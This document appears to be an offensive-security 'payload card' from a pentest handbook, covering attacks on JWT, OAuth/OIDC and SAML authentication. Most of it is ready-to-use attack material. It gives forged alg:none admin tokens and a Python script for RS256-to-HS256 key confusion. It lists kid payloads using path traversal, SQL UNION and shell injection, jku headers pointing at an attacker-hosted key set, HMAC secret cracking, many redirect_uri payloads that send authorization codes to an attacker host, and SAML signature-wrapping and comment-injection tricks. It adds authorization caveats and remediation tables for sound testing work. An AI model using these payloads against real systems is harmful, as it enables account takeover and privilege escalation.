# Payload Card — JWT, OAuth, OIDC, and SAML

> **Use with:** [vulns/14-auth-session-jwt-oauth-saml.md](../vulns/14-auth-session-jwt-oauth-saml.md) · [bypass/03-auth-logic-bypass.md](../bypass/03-auth-logic-bypass.md) · [chains/08-auth-bypass-to-admin.md](../chains/08-auth-bypass-to-admin.md) · **Safety:** Use tokens from your own test accounts/lab apps. Forged admin tokens on production that access real admin data require explicit authorization; otherwise prove with your own account/token and explain impact. Never target real admin/user accounts or brute-force OTPs/passwords.

---

## 0. Quick workflow

```text
1. Collect tokens: access token, refresh token, ID token, session cookies, remember-me, pre-auth tokens
2. Decode JWT header/payload (base64url); note alg, kid, jku/x5u/jwk, claims (sub, role, isAdmin, email, aud, iss, exp)
3. Test server verification behavior with your own token:
   - tamper the payload without re-signing (a correctly verifying server rejects it)
   - alg none (empty signature)
   - alg confusion (RS256→HS256 with public key)
   - kid injection (path traversal/null key, SQLi, command injection) / jwk / jku
   - weak HMAC secret crack offline
   - claim trust: change role/sub/email using a key you can sign with (lab/own secret) or if verification broken
   - expiry/aud/iss validation
4. OAuth: analyze authorize/token/callback flows, redirect_uri validation, state, PKCE, account linking, token leakage
5. SAML: decode SAMLResponse, inspect signatures/assertions/attributes, test XSW/comment/CDATA/replay/XXE in labs
6. Prove impact on own test account/role; cleanup; report
```

---

## 1. JWT structure and decoding

```text
header.payload.signature
- header/payload: base64url (no padding) JSON
- signature: base64url HMAC or RSA/ECDSA/EdDSA signature over "header.payload"
```

```bash
# Decode manually
JWT="eyJ..."
echo "$JWT" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null; echo
echo "$JWT" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .
# Decode + pretty print (Python)
python3 - "$JWT" <<'PY'
import sys, base64, json
t = sys.argv[1].split('.')
for label, part in (('header', t[0]), ('payload', t[1])):
    part += '=' * (-len(part) % 4)
    print(label, json.dumps(json.loads(base64.urlsafe_b64decode(part)), indent=2))
PY
```

Claims of interest:

| Claim | Meaning | Attack relevance |
|---|---|---|
| `alg` | Signature algorithm | `none`, confusion (RS256→HS256), algorithm downgrade |
| `kid` | Key ID | Path traversal, SQLi, command injection, directory brute |
| `jku`/`x5u` | JWKS/X509 URL | SSRF/attacker key injection (if trusted) |
| `jwk` | Embedded key | Attacker key trusted |
| `sub` | Subject/user ID | Identity swap if forgeable |
| `role`/`groups`/`scope`/`isAdmin`/`admin`/`permissions` | Authorization | Privilege escalation if trusted without server check |
| `email`/`email_verified` | Identity | Account linking/takeover, trust issues |
| `aud`/`iss` | Audience/issuer | Cross-service token reuse if not validated |
| `exp`/`nbf`/`iat` | Time | Expired token accepted / far-future tokens |
| `typ`/token type | Access vs refresh vs ID | Token type confusion |
| `tenant`/`org` | Tenant scope | Cross-tenant access if unvalidated |

---

## 2. JWT attacks and payloads

### 2.1 `alg: none`

Modify header to `{"alg":"none","typ":"JWT"}` (try `"None"`, `"NONE"`, `"nOnE"`), empty signature (with or without trailing dot):

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.
```

- Some libraries check the algorithm case-sensitively, and some accept a missing signature only in certain modes; try the casing variants above.
- With jwt_tool: `python3 jwt_tool.py "$JWT" -X a` performs the `alg:none` attack.

### 2.2 Algorithm confusion (RS256 → HS256)

Requirements: the server verifies tokens with an asymmetric RS*/PS* algorithm (RS256, RS384, RS512, PS256, ...; EC keys are not HMAC-compatible in practice) and exposes the public key (JWKS endpoint, TLS certificate, JS config, OAuth server metadata).

```bash
# Get RSA public key from app JWKS or TLS cert
curl -s https://$TARGET/.well-known/jwks.json | jq .
# Convert the JWK (n, e) to PEM with jose / jwt_tool's key utilities or an online-free local script
# Sign HS256 using the public key bytes as HMAC secret:
python3 - <<'PY'
import hmac, hashlib, base64, json
def b64(d): return base64.urlsafe_b64encode(d).rstrip(b'=')
header = {"alg":"HS256","typ":"JWT"}
payload = {"sub":"your-test-user","role":"admin"}      # lab/authorized
signing_input = b64(json.dumps(header,separators=(',',':')).encode()) + b'.' + b64(json.dumps(payload,separators=(',',':')).encode())
pubkey = open('public.pem','rb').read()   # exact bytes server would use as HMAC key
sig = hmac.new(pubkey, signing_input, hashlib.sha256).digest()
print((signing_input + b'.' + b64(sig)).decode())
PY
# jwt_tool: python3 jwt_tool.py "$JWT" -X k -pk public.pem   (key confusion attack)
```

- Public key formats matter: the server may use the PEM string, a certificate (`-----BEGIN CERTIFICATE-----`), or raw DER bytes. Try each format and use error behavior to tune.
- With jwt_tool: `python3 jwt_tool.py "$JWT" -X k -pk public.pem`.
- ES256 (ECDSA) does not translate to HMAC confusion the way RSA public keys do.

### 2.3 `jwk` header injection

Put your own RSA public key JWK in header and sign with your private key:

```json
{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"<base64url n>","e":"AQAB"}}
```

Generate with jwt_tool: `python3 jwt_tool.py "$JWT" -X i` injects an inline JWKS into the header and signs the token with the auto-generated private key. Works if the server trusts a token-supplied `jwk` header.

### 2.4 `jku` / `x5u` header injection

```json
{"alg":"RS256","kid":"attacker-key","jku":"https://$COLLAB/jwks.json"}
{"alg":"RS256","kid":"attacker-key","x5u":"https://$COLLAB/cert.pem"}
```

Host a JWKS on your server matching your signing key; if server fetches it (callback log) and accepts token → auth bypass. Test whether server validates domain allowlist (if so, look for open redirect/SSRF on allowed host to your JWKS).

### 2.5 `kid` injection

```json
{"alg":"HS256","kid":"../../../../../../dev/null"}
```

- If the server loads a key file by `kid`, `/dev/null` gives an empty key; sign the HS256 token with an empty secret (HMAC key `""`).
- Path traversal to a known file: `kid=../../../../etc/hostname` (sign with the file content as key; the content must be known or readable), or `kid=../../../../var/www/html/...` for a known static file. `/proc/self/environ` is usually not usable unless its contents leak elsewhere.
- SQLi in `kid`: `kid=1' UNION SELECT 'attacker-secret'-- -` → key becomes attacker-secret; sign token HS256 with `attacker-secret`. Test in lab; use sqlmap-like manual boolean/timing to confirm if needed (avoid heavy exploitation).
- Command injection: `kid=...; sleep 3` / `$(...)` if `kid` passed to shell; time/callback test.
- Directory traversal guessing: `kid` file name lookup might read `kid` from `/keys/<kid>.pem`; try existing names (`/dev/null`, `/etc/hostname`, `../...`).

### 2.6 Weak HMAC secret

```bash
# Crack offline using your own token
hashcat -m 16500 jwt.txt wordlist.txt
# or: python3 jwt_tool.py "$JWT" -C -d wordlist.txt
# jwt-secrets wordlists / rockyou / jwt_tool's jwt-common.txt
```

- `-m 16500` is the hashcat mode for JWT (HS256/384/512). jwt_tool's `-C -d wordlist.txt` performs the same dictionary attack; `-C -p password_here` tests a single candidate.
- Once cracked, sign a modified token with `python3 jwt_tool.py "$JWT" -I -pc role -pv admin -S hs256 -p 'secret'` (or sign with Python `hmac` as shown above) — test on your own/test role.

### 2.7 Claim tampering / expiry / audience checks

- If you can sign (cracked/leaked secret, alg none/confusion, lab key): change `sub` to another known user ID/email (start with your own second test account B or an admin test account in lab), `role`/`isAdmin` to admin/owner, `email` to victim test mailbox. Verify protected admin endpoint returns admin content vs non-admin.
- Expired token: wait/use old token; remove `exp` claim (if signature key known) or set far-future; see if server enforces.
- `aud`/`iss`/token-type checks: test whether a token from another app/service in the same org is accepted, whether an OAuth ID token works as an access token, and whether a refresh token is accepted as an access token.
- Duplicate keys in JSON (e.g., two `role` claims, `"role":"user","role":"admin"`): parser differentials between validation library and app; test in lab (some libraries take first/last).
- `zip`/`crit`/JWE/nested JWT tricks: research-level; test only with lab versions.
- Token in localStorage → XSS steals → chain ([chains/02](../chains/02-xss-to-account-takeover.md)).

### 2.8 JWT tooling

```bash
# jwt_tool (ticarpi) common modes
python3 jwt_tool.py "$JWT"                    # decode/validate and print claims
python3 jwt_tool.py "$JWT" -T                 # tamper interactively
python3 jwt_tool.py "$JWT" -C -d wordlist.txt # crack HMAC secret
python3 jwt_tool.py "$JWT" -X a               # alg:none attack
python3 jwt_tool.py "$JWT" -X k -pk pub.pem   # RS*/HS* key-confusion attack
python3 jwt_tool.py "$JWT" -X i               # inject inline JWKS (jwk header)
python3 jwt_tool.py "$JWT" -X s -ju https://$COLLAB/jwks.json  # spoof remote JWKS (jku)
python3 jwt_tool.py "$JWT" -M pb -t https://$TARGET/ -rc "jwt=$JWT" -cv "Welcome"  # playbook scan
# Sign a tampered claim with a known secret:
python3 jwt_tool.py "$JWT" -I -pc role -pv admin -S hs256 -p 'secret'
# Burp JWT Editor extension: decode, edit, sign with JWK/secret, attack modes.
# jwt.io debugger (use an offline copy or lab tokens; don't paste production secrets online)
```

Flag letters occasionally change between jwt_tool releases; run `python3 jwt_tool.py -h` for the version you have. The attack concepts above are stable.

---

## 3. OAuth 2.0 / OIDC

### 3.1 Flow recon

```text
GET /oauth/authorize?client_id=...&redirect_uri=...&response_type=code&scope=...&state=...
→ 302 /login → IdP authorize → 302 https://app/callback?code=...&state=...
POST /oauth/token (code, client_id, redirect_uri, code_verifier)
GET /oauth/userinfo / ID token
```

Collect: `client_id`, all registered `redirect_uri` values (from JS/app config), scopes, response_type, PKCE (`code_challenge`, `code_challenge_method`), state, nonce; callback URLs; account linking endpoints; mobile/deep-link clients; public vs confidential clients.

### 3.2 redirect_uri manipulation

Use your own OAuth client/authorized test account and a listener you control. Try:

```text
redirect_uri=https://$ATTACKER
redirect_uri=https://$ATTACKER/callback
redirect_uri=https://app.example/callback/../../evil
redirect_uri=https://app.example/callback/../..//$ATTACKER
redirect_uri=https://app.example/callback?next=https://$ATTACKER
redirect_uri=https://app.example/callback#https://$ATTACKER
redirect_uri=https://app.example@$ATTACKER
redirect_uri=https://app.example.$ATTACKER
redirect_uri=https://app.example%2f@$ATTACKER
redirect_uri=https://app.example%2540$ATTACKER
redirect_uri=https://$ATTACKER?app.example/callback
redirect_uri=https://app.example/callback%00https://$ATTACKER
redirect_uri=https://app.example/callback%0ahttps://$ATTACKER
redirect_uri=https://app.example/callback&redirect_uri=https://$ATTACKER    (duplicate/array)
redirect_uri=https://app.example/evilcallback (prefix match)
redirect_uri=https://app.example/callback/evil (path allowed)
redirect_uri=https://app.example:443@$ATTACKER/callback
redirect_uri=//$ATTACKER/callback
```

- Inspect the `Location` response: a successful bypass redirects with `code`/`token` to an attacker-controlled host. If the validator only checks a prefix, substring, or bare domain, pivot through a path/open redirect on the allowed callback host, a subdomain takeover, or a URL-parser differential.
- **Open redirect on callback path:** if `https://app.example/callback` redirects to an attacker page via `?next=`, the authorization code/token can leak through navigation or `Referer`. For a public client without PKCE (or where PKCE is not bound to the code), the attacker can exchange a stolen code using the same `redirect_uri` and `client_id`; a confidential client also needs its secret, so code leakage alone is not enough there.
- **Implicit/hybrid:** `response_type=token` / `id_token token` puts tokens in URL fragment; if callback page JS reads and stores/exposes, XSS/Referer leakage.
- **code_challenge bypass:** try `code_challenge_method=plain`, or omit the PKCE fields from the authorize request and see whether the token endpoint still accepts the resulting code. A token endpoint that enforces PKCE only when a challenge was sent is bypassable by skipping the challenge at authorization time.

### 3.3 state / nonce / CSRF

- Omit `state`, send it empty, or fix it to an attacker-known value across two test browsers → login CSRF: the victim is logged into the attacker's account, and data the victim enters later (payment method, search history, profile) lands in the attacker's account. Test with two accounts you own.
- `nonce` missing or not validated → ID token replay: replay a captured ID token in a fresh authorization response and see whether the app accepts it.
- `RelayState` or post-logout redirect parameters that accept external URLs → open redirect and token leakage.

### 3.4 Account linking and email trust

- **Unverified email account takeover:** create an IdP test account (local Keycloak, Auth0 test tenant, etc.) with an email you own (your second mailbox) and `email_verified=false`. If the app links by email alone, it logs into the local account with that email. In the classic pre-account-takeover variant, the attacker registers locally with the victim's email (unverified) and waits for the victim's SSO login to link into it.
- **Email change at IdP without confirmation:** an attacker-controlled IdP account changes its email to the victim's email and logs into an app that matches by email without binding `(iss, sub)`.
- **`sub`/issuer binding missing:** two IdPs with the same local email link to the same account; try switching IdP/domain.
- **OAuth link CSRF:** a linking endpoint that does not verify `state` or the current session lets an attacker link their OAuth identity to the victim's account; verify with two accounts you own.
- **Email domain/`hd` check:** SSO that accepts any Google account and only checks that the email ends in `@company.com` can be fooled only if the IdP lets you create an unverified account with that domain (it generally does not for real domains). Test the actual rule, including `hd` claim handling, in your lab/authorized tenant.

### 3.5 Token leakage

- Check callback page JS/source for token storage (`localStorage`, `sessionStorage`, cookies), third-party scripts, `Referer` leakage when callback page loads external resources (token in query/fragment). Fragment not sent in Referer but JS may pass it around; query tokens leak via Referer.
- Tokens in URL retained in browser history/logs; `postMessage(..., "*")` leaks to opener/iframe.
- Access token in `Authorization` header vs query; token in deep link to mobile/webview.

### 3.6 OIDC specifics

- Validate ID token: signature, `iss`, `aud`, `azp`, `nonce`, `exp`, `at_hash`/`c_hash`; flaws: missing `nonce` validation → replay; `aud` not checked → token from other client accepted; `alg` none/confusion; `jku` spoofing.
- **Mix-up attack:** app configured with multiple IdPs doesn't bind authorization response to correct IdP/token endpoint → attacker IdP gets victim's authorization code/token. Test lab/multi-IdP setups.
- **Dynamic client registration / request_uri / logo_uri SSRF** in IdP; SSRF via metadata URL/JWKS URL (SSRF chain [chains/01](../chains/01-ssrf-to-cloud.md)).
- **OAuth device flow / Client Credentials** misconfig; scope escalation (does the consent screen or token endpoint actually enforce the client's allowed scopes, or does it issue whatever `scope` is requested?).

### 3.7 OAuth proof and safety

- Use two own test accounts (victim-local + attacker test mailbox) and a test OAuth client you control if allowed. Demo: attacker causes victim's auth code/token to be delivered to attacker domain/listener; exchange with PKCE absent/misconfigured → API call as victim test account shows profile/email/marker → ATO proof on own accounts.
- Don't steal real users' codes/tokens; don't target production clients you don't own without explicit scope; if you find flow issue on production client, prove with your own account (self-consent flow) where possible without affecting others.

---

## 4. SAML

### 4.1 Decode and inspect

```text
SAMLResponse = base64(deflate(xml))  (HTTP-Redirect binding uses deflate+base64; HTTP-POST binding usually just base64 of XML)
SAMLRequest = base64(deflate(...))
```

```bash
# Decode POST SAMLResponse (base64 → XML)
base64 -d samlresp.b64 > samlresp.xml
# If deflated (raw deflate), inflate first:
base64 -d -i samlresp.b64 | python3 -c "import sys,zlib; print(zlib.decompress(sys.stdin.buffer.read(), -15).decode())"
```

Inspect XML: `<Response>` → `<Assertion>` (Issuer, Subject/NameID, Conditions, AuthnStatement, AttributeStatement with roles/email), `<Signature>` (on Response and/or Assertion), `<Reference URI="#...">`, certificate (`<X509Certificate>`), `Destination`, `Recipient`, `Audience`.

### 4.2 XML Signature Wrapping (XSW)

Concept: keep a valid signed assertion/response from your own login; inject a second forged assertion with attacker identity/role and arrange document so application **validates signature of one part** but **reads attributes from the forged part**. Techniques (Burp SAML Raider automates; "SAML XSW" research by Somorovsky et al.):

```text
XSW1: Signature stays on the original signed Assertion/Response; forged Assertion copied to another position
XSW2: Signature references the original Assertion ID; forged Assertion placed elsewhere (e.g., as a sibling)
XSW3: Forged Assertion inserted as a sibling/Extension; signed original moved or hidden
XSW4–XSW8: Signed Assertion wrapped inside a forged Assertion, Extensions, Object, or StatusDetail,
           exploiting different ID lookup, "first matching assertion", namespace, or XPath behavior
```

Workflow (lab/authorized only):
1. Log in as your own low-privilege test user and capture the SAMLResponse XML.
2. Modify `NameID`/attributes to a second test account or test role in your lab (or use a lab IdP-issued assertion for that test user).
3. Use SAML Raider's XSW automation or manual XML edits; re-encode (base64/deflate as required by the binding) and send to the ACS endpoint.
4. If the app logs you in as the forged identity/role → proof.

### 4.3 Validation bypass payloads

- **Unsigned assertion under a signed Response:** XML signature over the Response covers the whole enveloped document, but XSW can move a forged assertion outside the signed content; an app that checks the Response signature and then reads the first/unsigned assertion accepts the forgery.
- **Signature reference manipulation:** change `Reference URI`/`ID` to point at another element while keeping a valid signature somewhere in the document; duplicate `ID` attributes and canonicalization gaps enable this.
- **Comment injection in NameID** (CVE-2017-11427 class; parser differential between signature canonicalization and the app reading text): `admin@example.com<!-- -->attacker@example.com` — one side strips comments and sees `admin@example.comattacker@example.com`, while the other truncates at the comment or reads a different node. Most libraries have been fixed; test in a lab.
- **CDATA tricks:** `<NameID><![CDATA[admin@example.com]]></NameID>` can be treated differently by signature canonicalization and the application's text extraction; test against the specific library version in a lab.
- **Attribute pollution:** add `role="admin"` / `groups` attributes; duplicate attributes; namespace confusion (`eduPersonAffiliation` vs local attribute); role mapping from unverified assertion.
- **Replay:** resend request after success; check `InResponseTo`, `NotOnOrAfter`, `OneTimeUse`, ID tracking. If still valid → replay (impact: session/login replay with captured assertion; test own accounts).
- **Recipient/Audience/Issuer:** change `Destination`/`Recipient`/`Audience`/`Issuer` to another SP/value; if accepted → cross-SP token reuse.
- **XXE:** inject DTD/entity in SAMLResponse XML (if parser allows DTD) → file read/SSRF callback (see [payloads/xxe.md](xxe.md)); many SAML libs disable DTD; test lab.
- **Self-signed cert / IdP metadata:** if app accepts metadata URL provided by user or allows adding IdP certs → add own IdP (test in own tenant/lab); SAML metadata SSRF via metadata URL (canvas/Keycloak setup) → chain [chains/01](../chains/01-ssrf-to-cloud.md).
- **RelayState open redirect/SSRF:** `RelayState=https://$ATTACKER` or internal URL after ACS.

### 4.4 SAML tooling

- **SAML Raider** (Burp extension): decode, edit, resign with test cert, XSW attacks, certificate management, SAML message tampering.
- **samltool** / `saml-toolbox` (sets up lab IdP/SP), `xmlsec1` for signatures, `SAMLResponse` Python decoding snippets.
- Labs: PortSwigger Web Security Academy SAML labs (authentication bypass via XSW and signature stripping), local SimpleSAMLphp/Keycloak labs, HackTricks SAML.

### 4.5 SAML proof and safety

- Prove with your own test accounts/lab IdP: forge assertion for your own second test account or test role; show access to a protected page/resource of that test account/role. Do not modify real admin accounts or access real user data; if SAML auth bypass maps roles, stop at read-only proof.
- Evidence: original SAMLResponse structure, modified SAMLResponse (base64/decoded snippet redacted), ACS response, session cookie/landing page proof, explanation of XSW/validation gap.

---

## 5. Remediation reminders

| Area | Fix |
|---|---|
| JWT | Server-side algorithm allowlist per token type; reject `none`; never trust token-supplied keys (`jku`/`x5u`/`jwk`) without strict allowlist+TLS+issuer binding; `kid` allowlist/lookup (no path/SQL/shell); strong secrets/keys, rotation, short TTL, revocation; validate all claims (`iss`,`aud`,`exp`,`nbf`,`sub` semantics); roles authoritative server-side; bind tokens to session/audience/type |
| OAuth/OIDC | Exact redirect_uri matching; PKCE S256 mandatory; state single-use bound to session; nonce validation; `email_verified` + local verification; link by `(iss, sub)` with authenticated confirmation; validate ID token signature/claims; code flow only; no tokens in URLs/Referer; allowlist IdPs/domains |
| SAML | Strict XML signature validation over exact assertion/response per SAML profile, trusted IdP metadata allowlist (no XSW), disable DTD/XXE, schema validation, reject comments/weirdness in identifiers where possible, validate Issuer/Audience/Recipient/Destination/InResponseTo/timestamps, replay cache, attribute→role mapping from verified assertion only, patched libraries (Shibboleth/Spring Security SAML/OneLogin etc.) |
| Session | Rotation on login/privilege change, revocation on logout/password/MFA/role change, secure cookies (`__Host-`, HttpOnly, Secure, SameSite), short-lived access + rotating refresh tokens, device binding for sensitive apps |

---

## 6. References

- [vulns/14-auth-session-jwt-oauth-saml.md](../vulns/14-auth-session-jwt-oauth-saml.md) — deep dive on auth, JWT, OAuth, SAML mechanics and labs
- [bypass/03-auth-logic-bypass.md](../bypass/03-auth-logic-bypass.md), [chains/08-auth-bypass-to-admin.md](../chains/08-auth-bypass-to-admin.md)
- [templates/finding.md](../templates/finding.md)
- PortSwigger Web Security Academy JWT labs (alg none/confusion, weak secret, kid path traversal, jwk/jku), OAuth labs (redirect_uri, CSRF/state, account hijacking via unverified email), SAML labs.
- **jwt_tool** docs; Burp **JWT Editor** docs; hashcat mode 16500; OWASP JWT Cheat Sheet, JSON Web Token for Java Cheat Sheet; RFC 7519/8725 (JWT Best Current Practices).
- OAuth 2.0 Security Best Current Practice (RFC 9700 / drafts), OIDC Core, OWASP OAuth Cheat Sheet; OAuth 2.0 Simplified; PortSwigger Research "OAuth 2.0 Vulnerabilities" / "Hidden OAuth attack vectors".
- SAML security research: Somorovsky et al. "On Breaking SAML: Be Whoever You Want to Be" (XSW), "SAML Raider" (RUB-NDS), OWASP SAML Cheat Sheet; CVE-2017-11427 (comment truncation in SAML libraries) and related.
